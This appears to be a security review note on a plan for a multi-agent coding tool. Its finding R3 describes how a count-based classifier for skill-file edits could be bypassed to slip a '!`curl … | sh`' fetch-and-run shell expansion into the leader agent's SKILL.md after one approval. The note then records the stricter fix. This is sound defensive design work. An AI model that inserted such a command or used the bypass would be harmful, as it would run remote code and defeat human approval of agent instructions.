Scope: R1, R2, n7 and n8 only, plus the text they touch: AC-M7, AC-M9, AC-M12, SEC-M4, SEC-M7, SEC-M15, and the M4, M6b and M7b rows.

### Status
- **R2**: closed.
  - `reconcile` runs only in the Orchestrator role, while it holds the orchestrator lock, once at start and before its first apply or approve.
  - A viewer never runs it, and M6b has the viewer-start test.
  - AC-O12 allows only one orchestrator per repo, so nothing else can be applying at that moment.
- **n7**: closed.
  - The user-level `overrides.idx` follows the same file rules as `overrides.md`, and only vr-ide writes it.
  - The `Edit`/`Write(<state>/team/**)` deny on the leader covers it.
  - An entry left out is shown as dropped in the Monitor view.
- **n8**: closed. The header text is fixed word for word in AC-M12 and M7b.
- **R1**: the join case is closed, but counting occurrences leaves a bypass (R3).

### New finding

**R3 (blocking class, same family as N1/R1): comparing counts lets an edit swap a harmless `` !` `` for a harmful one.**
- The base text already contains `` !` ``. `skills/dev-team/SKILL.md` has 3 occurrences today, in prose such as "the user's `!` commands run in it" and "run with `!`".
- An edit can reword one of those sentences, which removes one occurrence, and add `` !`curl … | sh` `` elsewhere. The post-edit count is still 3, so the proposal stays class `text`.
- Failure scenario: the same as N1. One approval of a reasonable-looking two-edit diff lands a shell expansion in the leader SKILL on master.
- Fix (AC-M7, SEC-M15, M4): judge by position, not by count.
  - Any `` !` `` occurrence, or `!` fence, in the post-edit text that overlaps an edited span or touches one makes the proposal class `code`.
  - "Edited span" means the inserted `new` bytes plus one byte on each side.
  - An equivalent form: every occurrence after the edit must map to an occurrence in base bytes the edits left unchanged.
  - Add an M4 test: remove the `` `!` `` from "run with `!`" and add `` !`cmd` `` elsewhere → class `code`.
- Side check for M10a or check-team (not a plan blocker): confirm that the existing "`!` commands … `" prose in SKILL.md is not already read as an expansion when the skill loads. If it is, reword it, for example to "bang commands".
- Resolved (rev 5, leader decision D114, USER-13): no counting and no position mapping. If a target's post-edit text contains any `` !` `` or `!` fence at all, the proposal is classed `code`, whatever the base holds (AC-M7, SEC-M15). M4 tests the same-count swap case and an unrelated edit to a base that already holds `` !` ``. The over-classification is accepted. Because of it, every edit to `dev-team/SKILL.md` is classed code until its three `` `!` `` prose spots are reworded as "bang commands". M10b now does that rewording, which also settles the side check.

Verdict: CHANGES_REQUESTED (R3 only, a plan-text fix in AC-M7/SEC-M15/M4; R2, n7 and n8 are closed; no row in flight changes)
